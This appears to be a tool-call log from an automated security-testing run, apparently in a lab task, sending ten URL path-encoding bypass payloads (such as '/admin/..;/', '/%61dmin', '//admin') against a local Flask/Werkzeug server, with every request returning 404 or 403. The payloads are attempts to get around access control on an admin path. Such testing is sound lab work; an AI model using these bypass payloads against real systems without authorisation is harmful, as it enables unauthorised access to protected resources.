# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-5
- **Identifier**: path_encoding_bypass_10payload
- **Call ID**: 3IgUJ5waFD00SpeoGZND1vMan9c

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32803
concurrent: 5
delay-seconds: 0
https: "no"
max-body-size: 4096
method: GET
paths: |-
    /ADMIN
    /admin/
    /admin/..;/
    /%61dmin
    /admin%00/
    /admin.json
    /admin/./
    //admin
    /admin/../admin
    /admin;foo=bar
redirect-times: 0
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 10
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [1/10] /ADMIN -> Status: 404, Size: 207 bytes
[info] [2/10] /admin/ -> Status: 404, Size: 207 bytes
[info] [3/10] /admin/..;/ -> Status: 404, Size: 207 bytes
[info] [5/10] /admin%00/ -> Status: 404, Size: 207 bytes
[info] [4/10] /%61dmin -> Status: 403, Size: 213 bytes
[info] [6/10] /admin.json -> Status: 404, Size: 207 bytes
[info] [7/10] /admin/./ -> Status: 404, Size: 207 bytes
[info] [8/10] //admin -> Status: 403, Size: 213 bytes
[info] [10/10] /admin;foo=bar -> Status: 404, Size: 207 bytes
[info] [9/10] /admin/../admin -> Status: 404, Size: 207 bytes
[info] === Batch Request Summary ===
[info] Total: 10, Success: 10, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-3332662443.txt
[info] === Batch HTTP Request Results ===
Total Requests: 10
Successful: 10
Filtered: 0
Errors: 0

--- Request #1 ---
Path: /ADMIN
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.0.6 Python/3.8.20
Date: Thu, 03 Dec 2026 14:13:50 GMT
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #2 ---
Path: /admin/
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.0.6 Python/3.8.20
Date: Thu, 03 Dec 2026 14:13:50 GMT
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #3 ---
Path: /admin/..;/
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.0.6 Python/3.8.20
Date: Thu, 03 Dec 2026 14:13:50 GMT
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #5 ---
Path: /admin%00/
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.0.6 Python/3.8.20
Date: Thu, 03 Dec 2026 14:13:50 GMT
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #4 ---
Path: /%61dmin
Status: 403
Size: 213 bytes
HTTPS: false
Response:
HTTP/1.1 403 FORBIDDEN
Server: Werkzeug/3.0.6 Python/3.8.20
Date: Thu, 03 Dec 2026 14:13:50 GMT
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 213

<!doctype html>
<html lang=en>
<title>403 Forbidden</title>
<h1>Forbidden</h1>
<p>You don&#39;t have the permission to access the requested resource. It is either read-protected or not readable by the server.</p>


--- Request #6 ---
Path: /admin.json
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.0.6 Python/3.8.20
Date: Thu, 03 Dec 2026 14:13:50 GMT
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #7 ---
Path: /admin/./
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.0.6 Python/3.8.20
Date: Thu, 03 Dec 2026 14:13:50 GMT
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #8 ---
Path: //admin
Status: 403
Size: 213 bytes
HTTPS: false
Response:
HTTP/1.1 403 FORBIDDEN
Server: Werkzeug/3.0.6 Python/3.8.20
Date: Thu, 03 Dec 2026 14:13:50 GMT
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 213

<!doctype html>
<html lang=en>
<title>403 Forbidden</title>
<h1>Forbidden</h1>
<p>You don&#39;t have the permission to access the requested resource. It is either read-protected or not readable by the server.</p>


--- Request #10 ---
Path: /admin;foo=bar
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.0.6 Python/3.8.20
Date: Thu, 03 Dec 2026 14:13:50 GMT
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #9 ---
Path: /admin/../admin
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.0.6 Python/3.8.20
Date: Thu, 03 Dec 2026 14:13:50 GMT
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      /ADMIN                                             404      207       
[info] 2      /admin/                                            404      207       
[info] 3      /admin/..;/                                        404      207       
[info] 5      /admin%00/                                         404      207       
[info] 4      /%61dmin                                           403      213       
[info] 6      /admin.json                                        404      207       
[info] 7      /admin/./                                          404      207       
[info] 8      //admin                                            403      213       
[info] 10     /admin;foo=bar                                     404      207       
[info] 9      /admin/../admin                                    404      207       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
